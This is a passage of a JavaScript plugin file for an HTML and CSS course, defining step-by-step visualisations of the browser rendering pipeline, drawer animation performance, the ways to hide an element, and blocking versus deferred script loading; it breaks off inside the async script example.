/* ==========================================================================
   TechToday - HTML & CSS Course Interactive Animations
   92 deterministic step-by-step visualisations for Basic & Advanced Theory
   mechanisms and multi-approach Question walkthroughs.
   ========================================================================== */

window.COURSE_VIZ_PLUGINS = window.COURSE_VIZ_PLUGINS || [];

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        esc,
        cellsHTML,
        barsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        capHTML,
        bandHTML,
        arrowHTML,
        codeHTML,
        panesHTML,
        timelineHTML,
        scene,
        rowHTML,
        stackHTML,
    } = api;

    /* Helper: horizontal pipeline diagram of 3-6 boxes with arrows and optional sublabels */
    const pipelineSVG = (steps, states = {}, subs = {}, W = 820, H = 124) => {
        const n = steps.length;
        const gap = 24;
        const pad = 18;
        const bw = Math.floor((W - pad * 2 - gap * (n - 1)) / n);
        let body = "";
        steps.forEach((label, i) => {
            const x = pad + i * (bw + gap);
            body += boxHTML(x, 26, bw, 44, label, states[i] || "n-idle", subs[i] || "");
            if (i < n - 1) {
                const edgeState =
                    states[i] === "n-done" && states[i + 1]
                        ? "e-done"
                        : states[i] === "n-act"
                            ? "e-act"
                            : "e-idle";
                body += arrowHTML(x + bw + 3, 48, x + bw + gap - 3, 48, edgeState);
            }
        });
        return svgHTML(W, H, body);
    };

    /* Helper: CSS viewport / box-layout schematic rendered in crisp SVG */
    const layoutStageSVG = (W, H, outerLabel, boxes, captions = []) => {
        /* Keep the first row of boxes below the band label */
        const shift = Math.max(0, 34 - Math.min(34, ...boxes.map((b) => b.y)));
        H += shift;
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y + shift, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        captions.forEach((c) => {
            s += capHTML(c.x, c.y + shift, c.text, c.anchor || "middle");
        });
        return svgHTML(W, H, s);
    };

    /* Helper: builds a multi-step progressive trace widget (6-9 frames) from declarative step specs */
    const buildTraceFrames = (steps) =>
        steps.map((st) => ({
            stage: st.stage,
            note: st.note,
        }));

    /* Helper: like rowHTML, but a chip marked "is-bad" is red without the strike-through of .chip.is-out.
       Struck text suits an item that was removed, not a sentence that states a problem. */
    const factRow = (label, items) =>
        rowHTML(
            label,
            `<div class="chips">${items
                .map((it) =>
                    it.c === "is-bad"
                        ? `<span class="pane-item is-out">${esc(it.t)}</span>`
                        : `<span class="chip${it.c ? ` ${it.c}` : ""}">${esc(it.t)}</span>`
                )
                .join("")}</div>`
        );

    /* ======================================================================
       UNIT 1 — BASIC: DOCUMENT ARCHITECTURE & SEMANTIC HTML (Topics 1–5)
       ====================================================================== */

    VIZ["t01-render-pipeline"] = {
        title: "Critical Rendering Path: DOM + CSSOM to Composited Pixels",
        legend: [["lg-act", "active stage"], ["lg-done", "cached / complete"], ["lg-out", "excluded / skipped"]],
        options: [
            { value: "initial", label: "Initial Page Render (6 Stages)" },
            { value: "compositor", label: "Fast Path: transform / opacity Update" },
        ],
        build(opt = "initial") {
            const stages = ["1. DOM", "2. CSSOM", "3. Render Tree", "4. Layout", "5. Paint", "6. Composite"];
            /* Stages before `i` are done, stage `i` is active */
            const upTo = (i, extra = {}) => {
                const st = {};
                for (let j = 0; j < i; j++) st[j] = "n-done";
                if (i < stages.length) st[i] = "n-act";
                return Object.assign(st, extra);
            };
            if (opt === "compositor") {
                const skip = { 3: "skipped: 0 ms", 4: "skipped: 0 ms" };
                return buildTraceFrames([
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, upTo(6), { 5: "drawer layer ready" }),
                            layoutStageSVG(760, 100, "Screen: the closed drawer waits on its own GPU layer", [
                                { x: 40, y: 34, w: 200, h: 46, label: ".drawer translateX(-100%)", state: "n-idle" },
                                { x: 260, y: 34, w: 460, h: 46, label: "<main> (already painted)", state: "n-done" },
                            ])
                        ),
                        note: "The page is already painted. The closed <code>.drawer</code> has its own GPU layer and is moved off-screen with <code>transform: translateX(-100%)</code>.",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, { 0: "n-done", 1: "n-done" }),
                            factRow("click", [{ t: ".drawer.is-open { transform: translateX(0) }", c: "is-act" }])
                        ),
                        note: "The user opens the menu and JavaScript adds the class <code>is-open</code>. Only one property changes: <code>transform</code>. Which stages must run again?",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, upTo(2), { 2: "style: 1.8 ms" }),
                            factRow("click", [{ t: "transform: translateX(-100%)", c: "is-ghost" }, { t: "transform: translateX(0)", c: "is-act" }])
                        ),
                        note: "Style. The DOM and the CSSOM did not change. The browser only works out the new computed value of <code>transform</code> for the drawer: <code>1.8 ms</code>.",
                    },
                    {
                        stage: pipelineSVG(stages, upTo(2, { 2: "n-done", 3: "n-out" }), { 2: "1.8 ms", 3: skip[3] }),
                        note: "Layout? <code>transform</code> does not change the width, the height or the place of the box in the flow, and no neighbour moves. Layout is skipped: <code>0 ms</code>.",
                    },
                    {
                        stage: pipelineSVG(stages, upTo(2, { 2: "n-done", 3: "n-out", 4: "n-out" }), { 2: "1.8 ms", ...skip }),
                        note: "Paint? The pixels inside the drawer are the same as before, and its layer already holds them as a bitmap. Paint is skipped too: <code>0 ms</code>.",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, upTo(2, { 2: "n-done", 3: "n-out", 4: "n-out", 5: "n-act" }), { 2: "1.8 ms", ...skip, 5: "GPU: 0.9 ms" }),
                            layoutStageSVG(760, 100, "Screen: the GPU slides the finished bitmap into view", [
                                { x: 40, y: 34, w: 200, h: 46, label: ".drawer translateX(0)", state: "n-act" },
                                { x: 260, y: 34, w: 460, h: 46, label: "<main> (0 pixels repainted)", state: "n-done" },
                            ])
                        ),
                        note: "Composite. The GPU moves the existing drawer bitmap to its new place: <code>0.9 ms</code>. This happens on the compositor thread, so it stays smooth even when JavaScript is busy.",
                    },
                    {
                        stage: stackHTML(
                            factRow("transform", [{ t: "style 1.8", c: "is-done" }, { t: "composite 0.9", c: "is-done" }, { t: "= 2.7 ms", c: "is-done" }]),
                            factRow("left", [{ t: "style 1.8", c: "is-cmp" }, { t: "layout 4.6", c: "is-bad" }, { t: "paint 3.4", c: "is-bad" }, { t: "composite 0.9", c: "is-cmp" }, { t: "= 10.7 ms", c: "is-bad" }]),
                            factRow("120 Hz budget", [{ t: "8.33 ms per frame", c: "is-act" }])
                        ),
                        note: "One frame costs <code>1.8 + 0.9 = 2.7 ms</code>, well inside the <code>8.33 ms</code> of a 120 Hz screen. Animating <code>left</code> would add Layout and Paint: <code>10.7 ms</code>, too slow.",
                    },
                    {
                        stage: pipelineSVG(stages, upTo(6, { 3: "n-out", 4: "n-out" }), { ...skip, 5: "2.7 ms per frame" }),
                        note: "<b>Conclusion.</b> Animate <code>transform</code> and <code>opacity</code>: Layout and Paint are skipped, and only Style and Composite run in each frame.",
                    },
                ]);
            }
            const dom = (a, b, c) => ({ title: "DOM Tree", items: [{ text: "h1.banner", cls: a }, { text: "p.secret (display: none)", cls: b }, { text: "span.ghost (visibility: hidden)", cls: c }] });
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        pipelineSVG(stages, {}),
                        panesHTML([
                            { title: "HTML bytes", items: ["<h1 class=\"banner\">Hi</h1>", "<p class=\"secret\">Key</p>", "<span class=\"ghost\">...</span>"] },
                            { title: "CSS bytes", items: [".banner { padding: 16px }", ".secret { display: none }", ".ghost { visibility: hidden }"] },
                        ])
                    ),
                    note: "The server sends HTML with three elements inside <code>&lt;body&gt;</code> and a stylesheet with three rules. The screen is still empty: six stages must run first.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(0), { 0: "bytes to nodes" }),
                        panesHTML([dom("is-act", "is-act", "is-act"), { title: "Render Tree", items: [], empty: "needs the CSSOM first" }])
                    ),
                    note: "Stage 1, DOM. The parser reads the HTML and creates one node per tag: <code>h1.banner</code>, <code>p.secret</code> and <code>span.ghost</code>. All three are in the DOM, whatever the CSS says.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(1), { 1: "render-blocking" }),
                        panesHTML([
                            { title: "CSSOM Rules", items: [{ text: ".banner { padding: 16px }", cls: "is-act" }, { text: ".secret { display: none }", cls: "is-act" }, { text: ".ghost { visibility: hidden }", cls: "is-act" }] },
                            { title: "Screen", items: [], empty: "blank until the CSSOM is ready" },
                        ])
                    ),
                    note: "Stage 2, CSSOM. The stylesheet is parsed into rules. CSS is render-blocking: nothing is painted before the CSSOM is complete, so the user never sees unstyled HTML.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(2), { 2: "box or no box?" }),
                        panesHTML([dom("is-act", "", ""), { title: "Render Tree", items: [{ text: "Box(h1.banner)", cls: "is-done" }] }])
                    ),
                    note: "Stage 3, Render Tree. The browser walks the DOM and asks for each node: does it make a box? <code>h1.banner</code> is visible and has <code>padding: 16px</code>, so it gets a box.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(2), { 2: "box or no box?" }),
                        panesHTML([dom("is-done", "is-out", ""), { title: "Render Tree", items: [{ text: "Box(h1.banner)", cls: "is-done" }, { text: "p.secret: no box, left out", cls: "is-ghost" }] }])
                    ),
                    note: "<code>p.secret</code> has <code>display: none</code>. It makes no box at all, so it is left out of the Render Tree. It still exists in the DOM.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(2), { 2: "box or no box?" }),
                        panesHTML([dom("is-done", "is-out", "is-cmp"), { title: "Render Tree", items: [{ text: "Box(h1.banner)", cls: "is-done" }, { text: "Box(span.ghost): keeps its space", cls: "is-cmp" }] }])
                    ),
                    note: "<code>span.ghost</code> has <code>visibility: hidden</code>. It is invisible but still takes space, so it stays in the Render Tree. Result: 3 DOM nodes, 2 boxes.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(3), { 3: "x, y, w, h" }),
                        layoutStageSVG(760, 116, "Viewport, 760px wide", [
                            { x: 34, y: 34, w: 692, h: 36, label: "h1.banner (0, 0, 760 x 56)", state: "n-act" },
                            { x: 34, y: 76, w: 250, h: 26, label: "span.ghost (0, 56, 96 x 24)", state: "n-cmp" },
                        ])
                    ),
                    note: "Stage 4, Layout. Starting from the <code>760px</code> wide viewport, every box gets a position and a size: <code>h1.banner</code> at <code>(0, 0)</code> is <code>760 × 56</code>, <code>span.ghost</code> at <code>(0, 56)</code> is <code>96 × 24</code>.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(4), { 4: "draw commands" }),
                        factRow("display list", [{ t: "1. h1 background", c: "is-act" }, { t: "2. text \"Hi\"", c: "is-act" }, { t: "span.ghost: nothing to draw", c: "is-ghost" }])
                    ),
                    note: "Stage 5, Paint. The boxes become a list of drawing commands in stacking order, and the commands become bitmap tiles. The hidden <code>span.ghost</code> has a box, but nothing is drawn for it.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(5), { 5: "GPU layers" }),
                        factRow("GPU", [{ t: "painted tiles", c: "is-cmp" }, { t: "layers put together", c: "is-act" }, { t: "screen, 60 to 120 times per second", c: "is-act" }])
                    ),
                    note: "Stage 6, Composite. The painted tiles are uploaded to the GPU as layers and put together on the screen. Only now do the first pixels appear.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, upTo(6)),
                        factRow("result", [{ t: "DOM: 3 nodes", c: "is-cmp" }, { t: "Render Tree: 2 boxes", c: "is-done" }, { t: "visible: h1.banner", c: "is-done" }])
                    ),
                    note: "<b>Conclusion.</b> HTML becomes the DOM, CSS becomes the CSSOM and blocks rendering, the Render Tree keeps only nodes with a box, and then Layout, Paint and Composite produce the pixels.",
                },
            ]);
        },
    };

    VIZ["q01-drawer-pipeline"] = {
        title: "Off-Canvas Drawer Transition: left vs transform: translateX()",
        legend: [["lg-act", "stage running now"], ["lg-out", "extra work: layout / paint"], ["lg-done", "finished in time"], ["lg-cmp", "skipped"]],
        options: [
            { value: "transform", label: "Optimal: transform: translateX() (Compositor)" },
            { value: "left", label: "Baseline: left: -280px -> 0 (Main-Thread Jank)" },
        ],
        build(opt = "transform") {
            const stages = ["Style", "Layout", "Paint", "Composite"];
            const slow = opt === "left";
            const pos = (x) => (slow ? `left: ${x}px` : `translateX(${Math.round((x / 280) * 100)}%)`);
            const screen = (x, title, state, page = "page content", pageState = "n-idle") =>
                layoutStageSVG(760, 110, title, [
                    { x: 132 + Math.round(x * 0.38), y: 36, w: 180, h: 52, label: `drawer (${pos(x)})`, state },
                    { x: 340, y: 36, w: 380, h: 52, label: page, state: pageState },
                ]);
            if (slow) {
                const cost = { 0: "1.8 ms", 1: "4.6 ms", 2: "3.4 ms", 3: "0.9 ms" };
                return buildTraceFrames([
                    {
                        stage: stackHTML(
                            factRow("css", [{ t: ".drawer { left: -280px; transition: left 240ms }", c: "is-cmp" }, { t: ".is-open { left: 0 }", c: "is-act" }]),
                            screen(-280, "Closed drawer. 120 Hz screen: 8.33 ms per frame", "n-idle")
                        ),
                        note: "The drawer is closed at <code>left: -280px</code>. A click adds <code>is-open</code>, and the transition changes <code>left</code> a little in every frame. On a 120 Hz phone each frame has <code>8.33 ms</code>.",
                    },
                    {
                        stage: stackHTML(pipelineSVG(stages, { 0: "n-act" }, { 0: cost[0] }), screen(-180, "Frame 1: left goes from -280px to -180px", "n-act")),
                        note: "Frame 1, Style. The new value <code>left: -180px</code> is computed: <code>1.8 ms</code>.",
                    },
                    {
                        stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-out" }, { 0: cost[0], 1: cost[1] }), screen(-180, "Frame 1: the box moved, so positions are solved again", "n-out", "page content (checked again)", "n-cmp")),
                        note: "Layout. <code>left</code> is a geometry property. The position of the box is solved again, and the page is checked for boxes that depend on it: <code>4.6 ms</code>.",
                    },
                    {
                        stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-out", 2: "n-out" }, { 0: cost[0], 1: cost[1], 2: cost[2] }), screen(-180, "Frame 1: the drawer and the strip beside it are painted again", "n-out", "page content (strip repainted)", "n-out")),
                        note: "Paint. The drawer is drawn again at the new place, and the strip of page next to it is repainted: <code>3.4 ms</code>.",
                    },
                    {
                        stage: stackHTML(
                            pipelineSVG(stages, { 0: "n-done", 1: "n-out", 2: "n-out", 3: "n-act" }, cost),
                            factRow("frame 1", [{ t: "1.8 + 4.6 + 3.4 + 0.9 = 10.7 ms", c: "is-bad" }, { t: "budget 8.33 ms: missed", c: "is-bad" }])
                        ),
                        note: "Composite: <code>0.9 ms</code>. The whole frame took <code>10.7 ms</code>, more than <code>8.33 ms</code>. The screen refreshes without a new picture: one frame is dropped.",
                    },
                    {
                        stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-out", 2: "n-out", 3: "n-done" }, cost), screen(-80, "Frame 2: left: -80px, all four stages run again", "n-out")),
                        note: "Frame 2 moves to <code>left: -80px</code> and pays the full <code>10.7 ms</code> again. Nothing can be reused, because the geometry changed again.",
                    },
                    {
                        stage: stackHTML(
                            screen(0, "left: 0, the drawer is open", "n-cmp"),
                            factRow("240 ms", [{ t: "29 screen refreshes", c: "is-cmp" }, { t: "only about 14 new pictures", c: "is-bad" }])
                        ),
                        note: "The drawer arrives at <code>left: 0</code>. In <code>240 ms</code> the screen refreshed 29 times, but a new picture was ready only every second time. The user sees a stutter.",
                    },
                    {
                        stage: factRow("verdict", [{ t: "left: 10.7 ms per frame", c: "is-bad" }, { t: "budget: 8.33 ms", c: "is-cmp" }, { t: "frames are dropped", c: "is-bad" }]),
                        note: "<b>Conclusion.</b> Animating <code>left</code> runs Layout and Paint in every frame. <code>10.7 ms</code> of work cannot fit into <code>8.33 ms</code>.",
                    },
                ]);
            }
            const cost = { 0: "1.8 ms", 1: "skipped: 0 ms", 2: "skipped: 0 ms", 3: "GPU: 0.9 ms" };
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        factRow("css", [{ t: ".drawer { inset: 0 auto 0 0; transform: translateX(-100%) }", c: "is-cmp" }, { t: ".is-open { transform: translateX(0) }", c: "is-act" }]),
                        screen(-280, "Closed drawer. 120 Hz screen: 8.33 ms per frame", "n-idle")
                    ),
                    note: "The drawer is placed once at the left edge and pushed off-screen with <code>transform: translateX(-100%)</code>. A click adds <code>is-open</code>, and only <code>transform</code> changes.",
                },
                {
                    stage: stackHTML(pipelineSVG(stages, { 0: "n-act" }, { 0: cost[0] }), screen(-180, "Frame 1: translateX goes from -100% to -64%", "n-act")),
                    note: "Frame 1, Style. The new value <code>translateX(-64%)</code> is computed: <code>1.8 ms</code>.",
                },
                {
                    stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-cmp" }, { 0: cost[0], 1: cost[1] }), screen(-180, "Frame 1: the layout box did not move", "n-act", "page content (not touched)")),
                    note: "Layout is skipped. The box of the drawer keeps its place and its size; <code>transform</code> only changes where its picture is shown: <code>0 ms</code>.",
                },
                {
                    stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-cmp", 2: "n-cmp" }, { 0: cost[0], 1: cost[1], 2: cost[2] }), screen(-180, "Frame 1: the drawer bitmap is reused", "n-done", "page content (0 pixels repainted)")),
                    note: "Paint is skipped. The drawer was painted once into its own layer, and that bitmap is still correct: <code>0 ms</code>.",
                },
                {
                    stage: stackHTML(
                        pipelineSVG(stages, { 0: "n-done", 1: "n-cmp", 2: "n-cmp", 3: "n-act" }, cost),
                        factRow("frame 1", [{ t: "1.8 + 0.9 = 2.7 ms", c: "is-done" }, { t: "budget 8.33 ms: in time", c: "is-done" }])
                    ),
                    note: "Composite. The GPU moves the finished bitmap: <code>0.9 ms</code>. The whole frame took <code>2.7 ms</code>, far below <code>8.33 ms</code>.",
                },
                {
                    stage: stackHTML(pipelineSVG(stages, { 0: "n-done", 1: "n-cmp", 2: "n-cmp", 3: "n-done" }, cost), screen(-80, "Frame 2: translateX(-29%), again only Style and Composite", "n-act")),
                    note: "Frame 2 moves to <code>translateX(-29%)</code> and costs <code>2.7 ms</code> again. Every frame is this cheap.",
                },
                {
                    stage: stackHTML(
                        screen(0, "translateX(0), the drawer is open", "n-done"),
                        factRow("240 ms", [{ t: "29 screen refreshes", c: "is-cmp" }, { t: "29 new pictures", c: "is-done" }, { t: "visibility: visible", c: "is-act" }])
                    ),
                    note: "The drawer arrives at <code>translateX(0)</code>. All 29 frames were ready in time. <code>visibility: visible</code> puts its links back into the Tab order; the closed drawer has <code>visibility: hidden</code>.",
                },
                {
                    stage: factRow("verdict", [{ t: "transform: 2.7 ms per frame", c: "is-done" }, { t: "left: 10.7 ms per frame", c: "is-bad" }, { t: "about 4 times cheaper", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Place the drawer once and animate <code>transform</code>. Each frame needs only Style and Composite: <code>2.7 ms</code> instead of <code>10.7 ms</code>.",
                },
            ]);
        },
    };

    VIZ["q01-hiding-modes"] = {
        title: "Tree Participation: display: none vs visibility: hidden vs opacity: 0",
        legend: [["lg-done", "safe / intended"], ["lg-out", "ghost focus/click bug"], ["lg-cmp", "reserves box only"], ["lg-act", "current step"]],
        options: [
            { value: "optimal", label: "Optimal: Match Property to Tree Contract" },
            { value: "opacity-bug", label: "Baseline Bug: Bare opacity: 0 on Hidden Action" },
        ],
        build(opt = "optimal") {
            const head = { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "0,4": "is-head" };
            if (opt === "opacity-bug") {
                const toolbar = (a, b) => factRow("toolbar", [{ t: "[Delete Tenant] opacity: 0", c: a }, { t: "[Save Changes]", c: b }]);
                return buildTraceFrames([
                    {
                        stage: stackHTML(toolbar("is-ghost", ""), factRow("user sees", [{ t: "(empty gap)", c: "is-ghost" }, { t: "[Save Changes]", c: "" }])),
                        note: "The developer hides the <code>Delete Tenant</code> button with <code>opacity: 0</code> and nothing else. On the screen only <code>Save Changes</code> is visible.",
                    },
                    {
                        stage: stackHTML(toolbar("is-cmp", ""), factRow("render tree", [{ t: "box of Delete Tenant: still there", c: "is-cmp" }, { t: "box of Save Changes", c: "" }])),
                        note: "<code>opacity: 0</code> only makes the pixels transparent. The button keeps its box in the Render Tree, so it still takes its width and leaves an empty gap in the toolbar.",
                    },
                    {
                        stage: stackHTML(toolbar("is-bad", ""), factRow("Tab key", [{ t: "focus is on the invisible button", c: "is-bad" }])),
                        note: "A keyboard user presses <code>Tab</code> once. The focus goes to the invisible button, so the focus ring seems to disappear from the page.",
                    },
                    {
                        stage: stackHTML(toolbar("is-bad", ""), factRow("Enter key", [{ t: "click handler runs: tenant deleted", c: "is-bad" }])),
                        note: "The user presses <code>Enter</code> to see what happens. The focused button is activated, and the delete handler runs.",
                    },
                    {
                        stage: stackHTML(toolbar("is-bad", ""), factRow("screen reader", [{ t: "\"Delete Tenant, button\"", c: "is-bad" }])),
                        note: "The button is also still in the Accessibility Tree. A screen reader announces <code>Delete Tenant, button</code> to a user who should not know it exists.",
                    },
                    {
                        stage: stackHTML(toolbar("is-bad", ""), factRow("mouse", [{ t: "click in the empty gap hits the button", c: "is-bad" }])),
                        note: "A mouse click in the empty gap still lands on the transparent button, because hit-testing ignores <code>opacity</code>.",
                    },
                    {
                        stage: dataGridHTML(
                            [
                                ["CSS on the button", "Box", "Tab focus", "Screen reader", "Click"],
                                ["opacity: 0", "yes", "yes", "yes", "yes"],
                                ["opacity: 0 + visibility: hidden", "yes", "no", "no", "no"],
                                ["hidden / display: none", "no", "no", "no", "no"],
                            ],
                            { ...head, "1,2": "is-out", "1,3": "is-out", "1,4": "is-out", "2,2": "is-done", "2,3": "is-done", "2,4": "is-done", "3,1": "is-done", "3,2": "is-done", "3,3": "is-done", "3,4": "is-done" }
                        ),
                        note: "Compare the three ways to hide. Only <code>opacity: 0</code> alone leaves focus, the screen reader and clicks active. For this button the last row is right: it must not take space either.",
                    },
                    {
                        stage: factRow("fix", [{ t: "<button hidden>Delete Tenant</button>", c: "is-done" }, { t: "0 ghost Tab stops", c: "is-done" }, { t: "0 ghost clicks", c: "is-done" }]),
                        note: "<b>Conclusion.</b> <code>opacity: 0</code> hides only the pixels. Use <code>hidden</code> or <code>display: none</code> to remove a control, or add <code>visibility: hidden</code> when the box must stay.",
                    },
                ]);
            }
            const toolbar = (a, b, c) => factRow("toolbar", [{ t: "Delete Tenant", c: a }, { t: "status badge (96px)", c: b }, { t: "tooltip", c: c }, { t: "Save Changes", c: "" }]);
            return buildTraceFrames([
                {
                    stage: stackHTML(
                        toolbar("is-act", "is-act", "is-act"),
                        dataGridHTML(
                            [["Element", "What it needs while hidden"], ["Delete Tenant", "no box, no focus, no space"], ["status badge", "keep the 96px slot, show nothing"], ["tooltip", "fade out in 150ms, then no clicks"]],
                            { "0,0": "is-head", "0,1": "is-head" }
                        )
                    ),
                    note: "Three elements must be hidden, and each one needs something different. One CSS property cannot serve all three.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "", ""), factRow("case 1", [{ t: "<button hidden>", c: "is-act" }, { t: "display: none", c: "is-act" }, { t: "box: 0px", c: "is-done" }])),
                    note: "Case 1, <code>Delete Tenant</code>. The <code>hidden</code> attribute gives <code>display: none</code>. The button makes no box, so it takes no space in the toolbar.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "", ""), factRow("check", [{ t: "Tab: skips it", c: "is-done" }, { t: "screen reader: silent", c: "is-done" }, { t: "click: nothing to hit", c: "is-done" }])),
                    note: "Without a box the button is also out of the Tab order and the Accessibility Tree. Note: <code>hidden</code> is not access control. A user without permission should not receive the button at all.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "is-cmp", ""), factRow("case 2", [{ t: ".status-slot.is-muted { visibility: hidden }", c: "is-act" }, { t: "box: 96px kept", c: "is-cmp" }])),
                    note: "Case 2, the status badge. <code>visibility: hidden</code> hides the text but keeps the <code>96px</code> box, so the buttons next to it stay where they are.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "is-done", ""), factRow("check", [{ t: "badge shows \"Synced\" again", c: "is-done" }, { t: "neighbours moved 0px", c: "is-done" }, { t: "no focus while hidden", c: "is-done" }])),
                    note: "When the badge text comes back, nothing shifts: the slot was reserved all the time. While hidden, the badge cannot be focused and is not read aloud.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "is-done", "is-cmp"), factRow("case 3", [{ t: "opacity: 0", c: "is-act" }, { t: "visibility: hidden", c: "is-act" }, { t: "pointer-events: none", c: "is-act" }])),
                    note: "Case 3, the closed tooltip. <code>opacity: 0</code> makes it transparent, and <code>visibility: hidden</code> with <code>pointer-events: none</code> removes focus and clicks.",
                },
                {
                    stage: stackHTML(toolbar("is-ghost", "is-done", "is-act"), factRow("fade", [{ t: "0ms: visibility flips to visible", c: "is-cmp" }, { t: "0 to 150ms: opacity 0 to 1", c: "is-act" }, { t: "closing: visibility flips at 150ms", c: "is-cmp" }])),
                    note: "Adding <code>.is-visible</code> fades <code>opacity</code> from 0 to 1 in <code>150ms</code>. <code>visibility</code> cannot fade: it flips at the start when opening and at the end when closing, so the fade is always seen.",
                },
                {
                    stage: dataGridHTML(
                        [
                            ["Property", "Box", "A11y Tree", "Tab / Clicks", "Use it for"],
                            ["display: none / [hidden]", "no (0px)", "no", "no", "full removal"],
                            ["visibility: hidden", "yes (keeps slot)", "no", "no", "reserved space"],
                            ["opacity: 0 + visibility: hidden", "yes", "no", "no", "fades"],
                        ],
                        { ...head, "1,4": "is-done", "2,4": "is-done", "3,4": "is-done", "1,1": "is-done", "2,1": "is-cmp", "3,1": "is-cmp" }
                    ),
                    note: "<b>Conclusion.</b> Use <code>display: none</code> for full removal, <code>visibility: hidden</code> to keep the space, and <code>opacity</code> together with <code>visibility</code> for a fade.",
                },
            ]);
        },
    };

    VIZ["t02-script-loading"] = {
        title: "HTML Parser Timeline: Plain <script> vs async vs defer",
        legend: [["lg-done", "finished"], ["lg-act", "happening now"], ["lg-cmp", "ready, waiting"], ["lg-out", "parser stopped / wrong order"]],
        options: [
            { value: "defer", label: "<script defer> (Parallel + Ordered Post-DOM)" },
            { value: "blocking", label: "Plain <script> (Parser-Blocking Stall)" },
            { value: "async", label: "<script async> (Network-Race Interrupt)" },
        ],
        build(opt = "defer") {
            const T = opt === "blocking" ? 180 : 130;
            const bar = (from, to, label, state) => ({ at: from / T, width: (to - from) / T, label, state });
            const ticks = (opt === "blocking" ? [0, 60, 120, 180] : [0, 40, 80, 120]).map((ms) => ({ at: ms / T, label: `${ms}ms` }));
            const time = (now, lanes) => timelineHTML(760, lanes.map(([label, marks]) => ({ label, marks })), ticks, now === null ? undefined : now / T);
            if (opt === "blocking") {
                const head = bar(0, 20, "<head>", "n-done");
                return buildTraceFrames([
                    {
                        stage: stackHTML(
                            codeHTML(["<head>", "  <script src=\"app.js\"></script>", "</head>", "<body>", "  <main id=\"app\">Dashboard</main>", "</body>"], { 1: "is-act" }),
                            factRow("app.js", [{ t: "download: 45 ms", c: "is-cmp" }, { t: "run: 15 ms", c: "is-cmp" }, { t: "reads #app", c: "is-act" }])
                        ),
                        note: "A plain <code>&lt;script src=\"app.js\"&gt;</code> sits in <code>&lt;head&gt;</code>. The file needs <code>45 ms</code> to download, and its first line reads <code>#app</code> from the page.",
                    },
                    {
                        stage: time(20, [["HTML parser", [bar(0, 20, "<head>", "n-act")]], ["app.js", []]]),
                        note: "<code>t = 20 ms</code>. The parser reaches the script tag. A plain script may change the HTML that follows, so the parser must stop here until the script has run.",
                    },
                    {
                        stage: time(45, [["HTML parser", [head, bar(20, 45, "stopped", "n-out")]], ["app.js", [bar(20, 45, "fetch", "n-act")]]]),
                        note: "<code>t = 45 ms</code>. The file is on its way. The parser does nothing in this time: not one tag of <code>&lt;body&gt;</code> is read.",
                    },
                    {
                        stage: time(65, [["HTML parser", [head, bar(20, 65, "stopped", "n-out")]], ["app.js", [bar(20, 65, "fetched", "n-done")]]]),
                        note: "<code>t = 65 ms</code>. The download is complete after <code>45 ms</code>. The script must still run before the parser may continue.",
                    },
                    {
                        stage: stackHTML(
                            time(65, [["HTML parser", [head, bar(20, 65, "stopped", "n-out")]], ["app.js", [bar(20, 65, "fetched", "n-done"), bar(65, 80, "run", "n-act")]]]),
                            factRow("app.js", [{ t: "document.querySelector(\"#app\")", c: "is-act" }, { t: "null", c: "is-bad" }, { t: "the next line throws", c: "is-bad" }])
                        ),
                        note: "The script runs while the parser still stands in <code>&lt;head&gt;</code>. <code>&lt;main id=\"app\"&gt;</code> has not been parsed yet, so <code>querySelector(\"#app\")</code> returns <code>null</code>.",
                    },
                    {
                        stage: time(80, [["HTML parser", [head, bar(20, 80, "stopped for 60 ms", "n-out")]], ["app.js", [bar(20, 65, "fetched", "n-done"), bar(65, 80, "run", "n-out")]]]),
                        note: "<code>t = 80 ms</code>. The script has ended (with an error). Only now may the parser go on. It lost <code>45 + 15 = 60 ms</code>.",
                    },
                    {
                        stage: time(160, [["HTML parser", [head, bar(20, 80, "stopped for 60 ms", "n-out"), bar(80, 160, "parse <body>", "n-done")]], ["app.js", [bar(20, 65, "fetched", "n-done"), bar(65, 80, "run", "n-out")]]]),
                        note: "<code>t = 160 ms</code>. The DOM is complete. The HTML itself needs only <code>100 ms</code> of parsing; the plain script added <code>60 ms</code> before any content of <code>&lt;body&gt;</code> could appear.",
                    },
                    {
                        stage: stackHTML(
                            factRow("plain script", [{ t: "DOM ready at 160 ms", c: "is-bad" }, { t: "#app is null", c: "is-bad" }]),
                            factRow("defer", [{ t: "DOM ready at 100 ms", c: "is-done" }, { t: "#app is found", c: "is-done" }])
                        ),
                        note: "<b>Conclusion.</b> A plain script in <code>&lt;head&gt;</code> stops the parser for its whole download and run time, and it runs before the elements of <code>&lt;body&gt;</code> exist.",
                    },
                ]);
            }
            if (opt === "async") {
